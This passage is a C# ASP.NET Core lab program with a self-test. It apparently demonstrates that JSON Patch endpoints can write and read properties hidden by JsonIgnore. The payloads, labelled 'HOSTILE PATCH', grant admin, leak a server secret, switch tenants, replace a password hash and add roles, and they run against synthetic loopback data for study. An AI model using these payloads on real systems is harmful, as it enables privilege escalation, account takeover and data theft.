using System.Net.Http.Headers;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Hosting.Server;
using Microsoft.AspNetCore.Hosting.Server.Features;
using Microsoft.AspNetCore.Http.Features;
using Microsoft.AspNetCore.JsonPatch;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Mvc.Formatters;
using Microsoft.AspNetCore.Mvc.NewtonsoftJson;
using Microsoft.Extensions.Options;
using Newtonsoft.Json;
using Newtonsoft.Json.Serialization;

// V4-E304 final-premium local synthetic lab for V4-C023.
// All data is synthetic: alice, user-pass, attacker-pass, s3cr3t-server-only,
// victim-tenant-data-9001. Loopback only. No real target or credential.

var modeArg = args.FirstOrDefault(a => a.StartsWith("--mode=", StringComparison.Ordinal));
var mode = modeArg is null ? "global" : modeArg["--mode=".Length..];
var selfTest = args.Contains("--selftest");
var storeArg = args.FirstOrDefault(a => a.StartsWith("--store=", StringComparison.Ordinal));
var storePath = storeArg is null ? null : storeArg["--store=".Length..];
var portArg = args.FirstOrDefault(a => a.StartsWith("--port=", StringComparison.Ordinal));
var port = 5410;
if (portArg is not null && !int.TryParse(portArg["--port=".Length..], out port))
{
    throw new ArgumentException("--port must be an integer");
}
if (selfTest)
{
    port = 0;
}

Store.ResetAll();
Persist.Path = storePath;
if (!string.IsNullOrEmpty(storePath))
{
    Persist.Load();
}

var builder = WebApplication.CreateBuilder(args);
builder.WebHost.UseUrls($"http://127.0.0.1:{port}");
builder.Logging.SetMinimumLevel(Microsoft.Extensions.Logging.LogLevel.Warning);

if (mode == "hybrid")
{
    // Documented Microsoft.AspNetCore.JsonPatch 11.0.1 PACKAGE.md hybrid configuration:
    // System.Text.Json for the app's other formatters, inserted Newtonsoft JSON Patch formatter.
    var patchServices = new ServiceCollection()
        .AddLogging()
        .AddMvc()
        .AddNewtonsoftJson()
        .Services.BuildServiceProvider();
    var patchFormatter = patchServices.GetRequiredService<IOptions<MvcOptions>>().Value.InputFormatters
        .OfType<NewtonsoftJsonPatchInputFormatter>()
        .First();

    builder.Services.AddControllers(options => options.InputFormatters.Insert(0, patchFormatter));
}
else if (mode == "global")
{
    // Stock documented global AddNewtonsoftJson() configuration.
    builder.Services.AddControllers().AddNewtonsoftJson();
}
else
{
    throw new ArgumentException("--mode must be global or hybrid");
}

var app = builder.Build();
app.MapControllers();

app.MapGet("/whoami", (IOptions<MvcOptions> mvcOptions) =>
{
    return Results.Json(new
    {
        utc = DateTime.UtcNow.ToString("yyyy-MM-ddTHH:mm:ssZ"),
        runtime = Environment.Version.ToString(),
        framework = System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription,
        os = System.Runtime.InteropServices.RuntimeInformation.OSDescription,
        mode,
        inputFormatters = mvcOptions.Value.InputFormatters.Select(f => f.GetType().FullName).ToArray(),
        jsonPatchAssembly = LabUtil.Describe(typeof(JsonPatchDocument<GlobalUser>).Assembly),
        mvcNewtonsoftAssembly = LabUtil.Describe(typeof(NewtonsoftJsonPatchInputFormatter).Assembly),
        newtonsoftAssembly = LabUtil.Describe(typeof(JsonConvert).Assembly),
        appAssembly = LabUtil.Describe(typeof(SelfTest).Assembly),
        store = string.IsNullOrEmpty(Persist.Path) ? null : Persist.Path,
    });
});

app.MapGet("/api/contract", () =>
{
    var newtonsoftResolver = JsonSerializerSettingsProvider.CreateSerializerSettings().ContractResolver
        ?? new DefaultContractResolver();
    var stjOptions = app.Services.GetRequiredService<IOptions<Microsoft.AspNetCore.Mvc.JsonOptions>>().Value.JsonSerializerOptions;

    object DescribeKind(string kind, Type type)
    {
        var newtonsoftContract = newtonsoftResolver.ResolveContract(type) as JsonObjectContract;
        var newtonsoftProperties = newtonsoftContract?.Properties.Select(p => new
        {
            p.PropertyName,
            p.Ignored,
            p.Readable,
            p.Writable,
            propertyType = p.PropertyType?.Name ?? "?",
        }).ToArray() ?? Array.Empty<object>();

        var stjTypeInfo = stjOptions.GetTypeInfo(type);
        var stjProperties = stjTypeInfo.Properties.Select(p => new
        {
            p.Name,
            propertyType = p.PropertyType.Name,
            get = p.Get is not null,
            set = p.Set is not null,
            shouldSerialize = p.ShouldSerialize is not null,
        }).ToArray();

        return new
        {
            kind,
            newtonsoftContract = new
            {
                resolver = newtonsoftResolver.GetType().Name,
                namingStrategy = (newtonsoftResolver as DefaultContractResolver)?.NamingStrategy?.GetType().Name,
                properties = newtonsoftProperties,
            },
            systemTextJsonContract = new
            {
                properties = stjProperties,
            },
        };
    }

    return Results.Json(new
    {
        readerA_NewtonsoftPatchContract = DescribeKind("global", typeof(GlobalUser)),
        readerA_Dual = DescribeKind("dual", typeof(DualUser)),
        readerA_StjOnly = DescribeKind("stj", typeof(StjUser)),
        readerA_WhenReading = DescribeKind("whenreading", typeof(WhenReadingUser)),
    });
});

app.MapPost("/api/{kind}/login", (string kind, LoginRequest request) =>
{
    var info = Store.Auth(kind);
    if (request.Username != "alice" || info.PasswordHash != LabUtil.Sha256Hex(request.Password ?? ""))
    {
        return Results.Json(new { ok = false, reason = "invalid-credentials" }, statusCode: 401);
    }

    return Results.Json(new
    {
        ok = true,
        token = TokenService.Mint(kind, info.IsAdmin, info.TenantId),
        claims = new { user = "alice", kind, isAdmin = info.IsAdmin, tenant = info.TenantId },
    });
});

app.MapGet("/api/{kind}/admin/secret", (string kind, HttpRequest request) =>
{
    var claims = TokenService.Read(request.Headers.Authorization.ToString());
    if (claims is null || claims.K != kind || !claims.A)
    {
        return Results.StatusCode(403);
    }

    return Results.Json(new { admin = true, kind, data = "admin-only" });
});

app.MapGet("/api/{kind}/role", (string kind) =>
{
    return Store.RolesOf(kind).Contains("admin")
        ? Results.Json(new { admin = true, kind, via = "hidden-roles-list", data = "admin-role-only" })
        : Results.StatusCode(403);
});

app.MapGet("/api/{kind}/tenant/data", (string kind, HttpRequest request) =>
{
    var claims = TokenService.Read(request.Headers.Authorization.ToString());
    if (claims is null || claims.K != kind || !Store.TenantData.TryGetValue(claims.T, out var data))
    {
        return Results.StatusCode(403);
    }

    return Results.Json(new { tenant = claims.T, kind, data });
});

app.MapGet("/api/{kind}/feature", (string kind) =>
{
    var settings = Store.SettingsOf(kind);
    return Results.Json(new { kind, feature = settings.FeatureFlag, adminEnabled = settings.AdminEnabled });
});

app.MapPost("/api/{kind}/reset", (string kind) =>
{
    Store.Reset(kind);
    return Results.NoContent();
});

if (selfTest)
{
    await app.StartAsync();
    try
    {
        await SelfTest.RunAsync(app, mode);
    }
    finally
    {
        await app.StopAsync();
    }

    return;
}

await app.RunAsync();

public sealed class LoginRequest
{
    public string Username { get; set; } = "";
    public string Password { get; set; } = "";
}

public sealed record AuthInfo(string PasswordHash, bool IsAdmin, string TenantId);

public static class Store
{
    public static GlobalUser Global { get; set; } = new();
    public static DualUser Dual { get; set; } = new();
    public static StjUser Stj { get; set; } = new();
    public static WhenReadingUser WhenReading { get; set; } = new();

    public static readonly Dictionary<string, string> TenantData = new()
    {
        ["attacker-tenant"] = "attacker-tenant-data",
        ["victim-tenant"] = "victim-tenant-data-9001",
    };

    public static void ResetAll()
    {
        Global = new GlobalUser();
        Dual = new DualUser();
        Stj = new StjUser();
        WhenReading = new WhenReadingUser();
    }

    public static void Reset(string kind)
    {
        switch (kind)
        {
            case "global":
                Global = new GlobalUser();
                break;
            case "dual":
                Dual = new DualUser();
                break;
            case "stj":
                Stj = new StjUser();
                break;
            case "whenreading":
                WhenReading = new WhenReadingUser();
                break;
            default:
                throw new ArgumentException("unknown kind: " + kind);
        }
    }

    public static AuthInfo Auth(string kind) => kind switch
    {
        "global" => new AuthInfo(Global.PasswordHash, Global.IsAdmin, Global.TenantId),
        "dual" => new AuthInfo(Dual.PasswordHash, Dual.IsAdmin, Dual.TenantId),
        "stj" => new AuthInfo(Stj.PasswordHash, Stj.IsAdmin, Stj.TenantId),
        "whenreading" => new AuthInfo(WhenReading.PasswordHash, WhenReading.IsAdmin, WhenReading.TenantId),
        _ => throw new ArgumentException("unknown kind: " + kind),
    };

    public static HiddenSettings SettingsOf(string kind) => kind switch
    {
        "global" => Global.Settings,
        "dual" => Dual.Settings,
        "stj" => Stj.Settings,
        "whenreading" => WhenReading.Settings,
        _ => throw new ArgumentException("unknown kind: " + kind),
    };

    public static List<string> RolesOf(string kind) => kind switch
    {
        "global" => Global.Roles,
        "dual" => Dual.Roles,
        "stj" => Stj.Roles,
        "whenreading" => WhenReading.Roles,
        _ => throw new ArgumentException("unknown kind: " + kind),
    };
}

public static class Persist
{
    public static string? Path { get; set; }

    public static void Load()
    {
        if (string.IsNullOrEmpty(Path) || !File.Exists(Path))
        {
            return;
        }

        var snapshot = System.Text.Json.JsonSerializer.Deserialize<UserSnapshot>(File.ReadAllText(Path));
        if (snapshot is not null)
        {
            Store.Global = snapshot.ToUser();
        }
    }

    public static void Save(GlobalUser user)
    {
        if (string.IsNullOrEmpty(Path))
        {
            return;
        }

        File.WriteAllText(Path, System.Text.Json.JsonSerializer.Serialize(UserSnapshot.From(user), new JsonSerializerOptions { WriteIndented = true }));
    }
}

public sealed class UserSnapshot
{
    public string Name { get; set; } = "alice";
    public string PublicCopy { get; set; } = "";
    public bool IsAdmin { get; set; }
    public string ServerSecret { get; set; } = "s3cr3t-server-only";
    public string TenantId { get; set; } = "attacker-tenant";
    public string PasswordHash { get; set; } = "";
    public HiddenSettings Settings { get; set; } = new();
    public List<string> Roles { get; set; } = new() { "user" };

    public static UserSnapshot From(GlobalUser user) => new()
    {
        Name = user.Name,
        PublicCopy = user.PublicCopy,
        IsAdmin = user.IsAdmin,
        ServerSecret = user.ServerSecret,
        TenantId = user.TenantId,
        PasswordHash = user.PasswordHash,
        Settings = new HiddenSettings
        {
            FeatureFlag = user.Settings.FeatureFlag,
            AdminEnabled = user.Settings.AdminEnabled,
        },
        Roles = user.Roles.ToList(),
    };

    public GlobalUser ToUser()
    {
        var user = new GlobalUser
        {
            Name = Name,
            PublicCopy = PublicCopy,
            IsAdmin = IsAdmin,
            ServerSecret = ServerSecret,
            TenantId = TenantId,
            PasswordHash = PasswordHash,
            Settings = new HiddenSettings
            {
                FeatureFlag = Settings.FeatureFlag,
                AdminEnabled = Settings.AdminEnabled,
            },
        };
        user.Roles.Clear();
        user.Roles.AddRange(Roles);
        return user;
    }
}

public sealed class TokenPayload
{
    public string U { get; set; } = "";
    public bool A { get; set; }
    public string T { get; set; } = "";
    public string K { get; set; } = "";
}

public static class TokenService
{
    private static readonly byte[] Key = RandomNumberGenerator.GetBytes(32);

    public static string Mint(string kind, bool isAdmin, string tenant)
    {
        var payload = System.Text.Json.JsonSerializer.SerializeToUtf8Bytes(new TokenPayload
        {
            U = "alice",
            A = isAdmin,
            T = tenant,
            K = kind,
        });
        var encoded = LabUtil.Base64Url(payload);
        var signature = HMACSHA256.HashData(Key, Encoding.UTF8.GetBytes(encoded));
        return encoded + "." + LabUtil.Base64Url(signature);
    }

    public static TokenPayload? Read(string authorization)
    {
        const string prefix = "Bearer ";
        if (!authorization.StartsWith(prefix, StringComparison.Ordinal))
        {
            return null;
        }

        var token = authorization[prefix.Length..].Trim();
        var dot = token.IndexOf('.');
        if (dot <= 0 || dot == token.Length - 1)
        {
            return null;
        }

        var encoded = token[..dot];
        var signatureText = token[(dot + 1)..];
        byte[] signature;
        try
        {
            signature = LabUtil.FromBase64Url(signatureText);
        }
        catch
        {
            return null;
        }

        var expected = HMACSHA256.HashData(Key, Encoding.UTF8.GetBytes(encoded));
        if (!CryptographicOperations.FixedTimeEquals(signature, expected))
        {
            return null;
        }

        try
        {
            return System.Text.Json.JsonSerializer.Deserialize<TokenPayload>(LabUtil.FromBase64Url(encoded));
        }
        catch
        {
            return null;
        }
    }
}

public class HiddenSettings
{
    public string FeatureFlag { get; set; } = "off";
    public bool AdminEnabled { get; set; }
}

public class GlobalUser
{
    public string Name { get; set; } = "alice";
    public string PublicCopy { get; set; } = "";

    [Newtonsoft.Json.JsonIgnore]
    public bool IsAdmin { get; set; }

    [Newtonsoft.Json.JsonIgnore]
    public string ServerSecret { get; set; } = "s3cr3t-server-only";

    [Newtonsoft.Json.JsonIgnore]
    public string TenantId { get; set; } = "attacker-tenant";

    [Newtonsoft.Json.JsonIgnore]
    public string PasswordHash { get; set; } = LabUtil.Sha256Hex("user-pass");

    [Newtonsoft.Json.JsonIgnore]
    public HiddenSettings Settings { get; set; } = new();

    [Newtonsoft.Json.JsonIgnore]
    public List<string> Roles { get; } = new() { "user" };
}

public class DualUser
{
    public string Name { get; set; } = "alice";
    public string PublicCopy { get; set; } = "";

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public bool IsAdmin { get; set; }

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public string ServerSecret { get; set; } = "s3cr3t-server-only";

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public string TenantId { get; set; } = "attacker-tenant";

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public string PasswordHash { get; set; } = LabUtil.Sha256Hex("user-pass");

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public HiddenSettings Settings { get; set; } = new();

    [Newtonsoft.Json.JsonIgnore]
    [System.Text.Json.Serialization.JsonIgnore]
    public List<string> Roles { get; } = new() { "user" };
}

public class StjUser
{
    public string Name { get; set; } = "alice";
    public string PublicCopy { get; set; } = "";

    [System.Text.Json.Serialization.JsonIgnore]
    public bool IsAdmin { get; set; }

    [System.Text.Json.Serialization.JsonIgnore]
    public string ServerSecret { get; set; } = "s3cr3t-server-only";

    [System.Text.Json.Serialization.JsonIgnore]
    public string TenantId { get; set; } = "attacker-tenant";

    [System.Text.Json.Serialization.JsonIgnore]
    public string PasswordHash { get; set; } = LabUtil.Sha256Hex("user-pass");

    [System.Text.Json.Serialization.JsonIgnore]
    public HiddenSettings Settings { get; set; } = new();

    [System.Text.Json.Serialization.JsonIgnore]
    public List<string> Roles { get; } = new() { "user" };
}

public class WhenReadingUser
{
    public string Name { get; set; } = "alice";
    public string PublicCopy { get; set; } = "";

    [System.Text.Json.Serialization.JsonIgnore(Condition = System.Text.Json.Serialization.JsonIgnoreCondition.WhenReading)]
    public bool IsAdmin { get; set; }

    [System.Text.Json.Serialization.JsonIgnore(Condition = System.Text.Json.Serialization.JsonIgnoreCondition.WhenReading)]
    public string TenantId { get; set; } = "attacker-tenant";

    [System.Text.Json.Serialization.JsonIgnore(Condition = System.Text.Json.Serialization.JsonIgnoreCondition.WhenReading)]
    public HiddenSettings Settings { get; set; } = new();

    [System.Text.Json.Serialization.JsonIgnore(Condition = System.Text.Json.Serialization.JsonIgnoreCondition.WhenReading)]
    public List<string> Roles { get; } = new() { "user" };

    [System.Text.Json.Serialization.JsonIgnore]
    public string ServerSecret { get; set; } = "s3cr3t-server-only";

    [System.Text.Json.Serialization.JsonIgnore]
    public string PasswordHash { get; set; } = LabUtil.Sha256Hex("user-pass");
}

[ApiController]
[Route("api/global/users")]
public class GlobalUsersController : ControllerBase
{
    [HttpGet]
    public IActionResult Get() => Ok(Store.Global);

    [HttpPut]
    public IActionResult Put([FromBody] GlobalUser model)
    {
        Store.Global = model;
        Persist.Save(Store.Global);
        return Ok(Store.Global);
    }

    [HttpPatch]
    public IActionResult Patch([FromBody] JsonPatchDocument<GlobalUser> patch)
    {
        if (patch is null)
        {
            return BadRequest("No patch document was bound.");
        }

        patch.ApplyTo(Store.Global, ModelState);
        if (!ModelState.IsValid)
        {
            return BadRequest(ModelState);
        }

        Persist.Save(Store.Global);
        return Ok(Store.Global);
    }
}

[ApiController]
[Route("api/dual/users")]
public class DualUsersController : ControllerBase
{
    [HttpGet]
    public IActionResult Get() => Ok(Store.Dual);

    [HttpPut]
    public IActionResult Put([FromBody] DualUser model)
    {
        Store.Dual = model;
        return Ok(Store.Dual);
    }

    [HttpPatch]
    public IActionResult Patch([FromBody] JsonPatchDocument<DualUser> patch)
    {
        if (patch is null)
        {
            return BadRequest("No patch document was bound.");
        }

        patch.ApplyTo(Store.Dual, ModelState);
        if (!ModelState.IsValid)
        {
            return BadRequest(ModelState);
        }

        return Ok(Store.Dual);
    }
}

[ApiController]
[Route("api/stj/users")]
public class StjUsersController : ControllerBase
{
    [HttpGet]
    public IActionResult Get() => Ok(Store.Stj);

    [HttpPut]
    public IActionResult Put([FromBody] StjUser model)
    {
        Store.Stj = model;
        return Ok(Store.Stj);
    }

    [HttpPatch]
    public IActionResult Patch([FromBody] JsonPatchDocument<StjUser> patch)
    {
        if (patch is null)
        {
            return BadRequest("No patch document was bound.");
        }

        patch.ApplyTo(Store.Stj, ModelState);
        if (!ModelState.IsValid)
        {
            return BadRequest(ModelState);
        }

        return Ok(Store.Stj);
    }
}

[ApiController]
[Route("api/whenreading/users")]
public class WhenReadingUsersController : ControllerBase
{
    [HttpGet]
    public IActionResult Get() => Ok(Store.WhenReading);

    [HttpPut]
    public IActionResult Put([FromBody] WhenReadingUser model)
    {
        Store.WhenReading = model;
        return Ok(Store.WhenReading);
    }

    [HttpPatch]
    public IActionResult Patch([FromBody] JsonPatchDocument<WhenReadingUser> patch)
    {
        if (patch is null)
        {
            return BadRequest("No patch document was bound.");
        }

        patch.ApplyTo(Store.WhenReading, ModelState);
        if (!ModelState.IsValid)
        {
            return BadRequest(ModelState);
        }

        return Ok(Store.WhenReading);
    }
}

public static class SelfTest
{
    private static readonly List<string> Failures = new();

    public static async Task RunAsync(WebApplication app, string mode)
    {
        Failures.Clear();
        var address = app.Services.GetRequiredService<IServer>().Features.Get<IServerAddressesFeature>()!.Addresses.First();
        using var client = new HttpClient { BaseAddress = new Uri(address) };

        Console.WriteLine("# V4-E304 final-premium lab");
        Console.WriteLine("# UTC: " + DateTime.UtcNow.ToString("yyyy-MM-ddTHH:mm:ssZ"));
        Console.WriteLine("# config mode: " + mode);
        Console.WriteLine("# base: " + address);
        Console.WriteLine();

        await GetAndPrintAsync(client, "/whoami", "whoami (runtime, formatters, loaded assembly hashes)");
        await GetAndPrintAsync(client, "/api/contract", "reader A/B contracts for global, dual and STJ-only models");

        if (mode == "global")
        {
            await TestHiddenKindAsync(client, "global");
            await TestControlKindAsync(client, "stj");
            await TestControlKindAsync(client, "whenreading");
        }
        else
        {
            await TestHiddenKindAsync(client, "stj");
            await TestHiddenKindAsync(client, "dual");
            await TestWhenReadingKindAsync(client, "whenreading");
            await TestControlKindAsync(client, "global");
        }

        Console.WriteLine();
        if (Failures.Count == 0)
        {
            Console.WriteLine("SELFTEST_PASS");
            return;
        }

        Console.WriteLine("SELFTEST_FAIL count=" + Failures.Count);
        foreach (var failure in Failures)
        {
            Console.WriteLine("FAILED: " + failure);
        }

        throw new InvalidOperationException("self-test failures: " + string.Join("; ", Failures));
    }

    private static async Task TestHiddenKindAsync(HttpClient client, string kind)
    {
        var route = "/api/" + kind + "/users";
        Console.WriteLine();
        Console.WriteLine("## ACTIVE KIND " + kind + " (normal contract hides the field)");
        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset " + kind + " before baseline");

        await GetAndPrintAsync(client, route, "GET " + kind + " baseline (hidden fields must be absent)");
        var baselineGet = await SendAsync(client, HttpMethod.Get, route);
        Check(!baselineGet.Body.Contains("isAdmin", StringComparison.OrdinalIgnoreCase) &&
              !baselineGet.Body.Contains("serverSecret", StringComparison.OrdinalIgnoreCase),
            kind + " baseline GET omits hidden isAdmin/serverSecret");

        var baselineLogin = await LoginAsync(client, kind, "user-pass");
        Print("login baseline " + kind + " (user-pass)", baselineLogin.Status, baselineLogin.Body);
        Check(baselineLogin.Status == 200, kind + " baseline login is 200");
        Check(baselineLogin.Token is not null, kind + " baseline login returns a token");
        var baselineAdmin = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: baselineLogin.Token);
        Print("admin with baseline token (must be 403)", baselineAdmin.Status, baselineAdmin.Body);
        Check(baselineAdmin.Status == 403, kind + " baseline admin is 403");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before normal PUT control");
        await SendAndPrintAsync(client, HttpMethod.Put, route,
            "{\"name\":\"bob\",\"publicCopy\":\"put-copy\",\"isAdmin\":true,\"serverSecret\":\"overwritten-by-put\",\"tenantId\":\"victim-tenant\",\"passwordHash\":\"overwritten-hash\",\"settings\":{\"featureFlag\":\"on\",\"adminEnabled\":true},\"roles\":[\"admin\"]}",
            "application/json", null, "normal JSON PUT with hidden values (control: normal binding must honor the normal contract)");
        var afterPutGet = await SendAsync(client, HttpMethod.Get, route);
        Print("GET after normal PUT (hidden members must still be absent)", afterPutGet.Status, afterPutGet.Body);
        Check(!afterPutGet.Body.Contains("isAdmin", StringComparison.OrdinalIgnoreCase) &&
              !afterPutGet.Body.Contains("serverSecret", StringComparison.OrdinalIgnoreCase),
            kind + " normal PUT leaves hidden members absent from GET");
        var afterPutLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after normal PUT (must still succeed with user-pass)", afterPutLogin.Status, afterPutLogin.Body);
        Check(afterPutLogin.Status == 200, kind + " normal PUT does not overwrite PasswordHash");
        var afterPutAdmin = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: afterPutLogin.Token);
        Print("admin after normal PUT (must be 403)", afterPutAdmin.Status, afterPutAdmin.Body);
        Check(afterPutAdmin.Status == 403, kind + " normal PUT leaves IsAdmin false");
        var afterPutFeature = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/feature");
        Print("feature after normal PUT (must be off/false)", afterPutFeature.Status, afterPutFeature.Body);
        Check(afterPutFeature.Body.Contains("\"feature\":\"off\"", StringComparison.OrdinalIgnoreCase) &&
              afterPutFeature.Body.Contains("\"adminEnabled\":false", StringComparison.OrdinalIgnoreCase),
            kind + " normal PUT does not bind hidden Settings");
        var afterPutRole = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/role");
        Print("role after normal PUT (must be 403)", afterPutRole.Status, afterPutRole.Body);
        Check(afterPutRole.Status == 403, kind + " normal PUT does not bind hidden Roles");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before hostile hidden IsAdmin write");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/isAdmin\",\"value\":true}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /isAdmin -> true");
        var adminLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after hidden IsAdmin write (re-minted claims)", adminLogin.Status, adminLogin.Body);
        Check(adminLogin.Status == 200 && adminLogin.Body.Contains("\"isAdmin\":true", StringComparison.OrdinalIgnoreCase),
            kind + " hidden IsAdmin write is re-minted in login claims");
        var adminAfterPatch = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: adminLogin.Token);
        Print("admin after hidden IsAdmin write (must be 200)", adminAfterPatch.Status, adminAfterPatch.Body);
        Check(adminAfterPatch.Status == 200, kind + " hidden IsAdmin write reaches admin endpoint");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before secret copy");
        var copyResult = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"copy\",\"from\":\"/serverSecret\",\"path\":\"/name\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH copy /serverSecret -> /name");
        Check(copyResult.Status == 200 && copyResult.Body.Contains("s3cr3t-server-only", StringComparison.Ordinal),
            kind + " hidden secret read via copy to exposed name");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before test oracle");
        var testResult = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"test\",\"path\":\"/serverSecret\",\"value\":\"wrong-guess\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH test /serverSecret with wrong guess");
        Check(testResult.Status == 400 && testResult.Body.Contains("s3cr3t-server-only", StringComparison.Ordinal),
            kind + " hidden secret leaks in test error body");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before tenant write");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/tenantId\",\"value\":\"victim-tenant\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /tenantId -> victim-tenant");
        var tenantLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after hidden TenantId write", tenantLogin.Status, tenantLogin.Body);
        Check(tenantLogin.Status == 200 && tenantLogin.Body.Contains("\"tenant\":\"victim-tenant\"", StringComparison.OrdinalIgnoreCase),
            kind + " hidden TenantId write changes tenant claim");
        var tenantData = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/tenant/data", token: tenantLogin.Token);
        Print("tenant data after hidden TenantId write (must be victim data)", tenantData.Status, tenantData.Body);
        Check(tenantData.Status == 200 && tenantData.Body.Contains("victim-tenant-data-9001", StringComparison.Ordinal),
            kind + " hidden TenantId write reaches victim tenant data");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before password hash write");
        var attackerHash = LabUtil.Sha256Hex("attacker-pass");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/passwordHash\",\"value\":\"" + attackerHash + "\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /passwordHash with sha256(attacker-pass)");
        var oldLogin = await LoginAsync(client, kind, "user-pass");
        Print("login with original user-pass after hidden PasswordHash write (must be 401)", oldLogin.Status, oldLogin.Body);
        Check(oldLogin.Status == 401, kind + " hidden PasswordHash write invalidates the original password");
        var newLogin = await LoginAsync(client, kind, "attacker-pass");
        Print("login with attacker-pass after hidden PasswordHash write (must be 200)", newLogin.Status, newLogin.Body);
        Check(newLogin.Status == 200, kind + " hidden PasswordHash write accepts the chosen password");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before nested settings");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/settings/featureFlag\",\"value\":\"on\"},{\"op\":\"replace\",\"path\":\"/settings/adminEnabled\",\"value\":true}]",
            "application/json-patch+json", null, "HOSTILE PATCH nested hidden Settings traversal");
        var feature = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/feature");
        Print("feature after nested hidden Settings patch (must be on/true)", feature.Status, feature.Body);
        Check(feature.Status == 200 && feature.Body.Contains("\"feature\":\"on\"", StringComparison.OrdinalIgnoreCase) &&
              feature.Body.Contains("\"adminEnabled\":true", StringComparison.OrdinalIgnoreCase),
            kind + " nested hidden Settings write is observed");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before roles list add");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"add\",\"path\":\"/roles/-\",\"value\":\"admin\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH add /roles/- admin (setter-less hidden list)");
        var role = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/role");
        Print("role after hidden Roles add (must be 200)", role.Status, role.Body);
        Check(role.Status == 200, kind + " hidden getter-only Roles list is writable");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before negative and benign controls");
        var negative = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/noSuchProperty\",\"value\":1}]",
            "application/json-patch+json", null, "negative control PATCH /noSuchProperty (must be 400)");
        Check(negative.Status == 400, kind + " negative /noSuchProperty is 400");
        var benign = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/name\",\"value\":\"carol\"}]",
            "application/json-patch+json", null, "benign control PATCH exposed /name (must be 200)");
        Check(benign.Status == 200, kind + " benign exposed /name is 200");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before media-type variation");
        if (kind == "global")
        {
            await SendAndPrintAsync(client, HttpMethod.Patch, route,
                "[{\"op\":\"replace\",\"path\":\"/isAdmin\",\"value\":true}]",
                "application/json", null, "media-type variation PATCH with application/json (global config: regular Newtonsoft formatter)");
            Check((await SendAsync(client, HttpMethod.Get, route)).Status == 200, "application/json PATCH response is 200");
            var jsonMediaLogin = await LoginAsync(client, kind, "user-pass");
            Print("login after application/json PATCH", jsonMediaLogin.Status, jsonMediaLogin.Body);
            Check(jsonMediaLogin.Body.Contains("\"isAdmin\":true", StringComparison.OrdinalIgnoreCase),
                "application/json PATCH writes hidden IsAdmin in global config");
        }
        else
        {
            var jsonMedia = await SendAndPrintAsync(client, HttpMethod.Patch, route,
                "[{\"op\":\"replace\",\"path\":\"/isAdmin\",\"value\":true}]",
                "application/json", null, "media-type control PATCH with application/json (hybrid: STJ regular formatter)");
            Check(jsonMedia.Status == 400, "application/json PATCH in hybrid config is 400 (legacy patch document not bindable by STJ)");
        }
    }

    private static async Task TestWhenReadingKindAsync(HttpClient client, string kind)
    {
        var route = "/api/" + kind + "/users";
        Console.WriteLine();
        Console.WriteLine("## WHEN-READING KIND " + kind + " (output-visible, normal STJ input ignores it; hybrid Newtonsoft patch writes it)");
        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset " + kind + " before baseline");

        var baselineGet = await SendAsync(client, HttpMethod.Get, route);
        Print("GET " + kind + " baseline (isAdmin output-visible via WhenReading; serverSecret/passwordHash Always-hidden)", baselineGet.Status, baselineGet.Body);
        Check(baselineGet.Status == 200 && baselineGet.Body.Contains("\"isAdmin\":false", StringComparison.OrdinalIgnoreCase),
            kind + " baseline GET exposes output-visible isAdmin");
        Check(!baselineGet.Body.Contains("serverSecret", StringComparison.OrdinalIgnoreCase) &&
              !baselineGet.Body.Contains("passwordHash", StringComparison.OrdinalIgnoreCase),
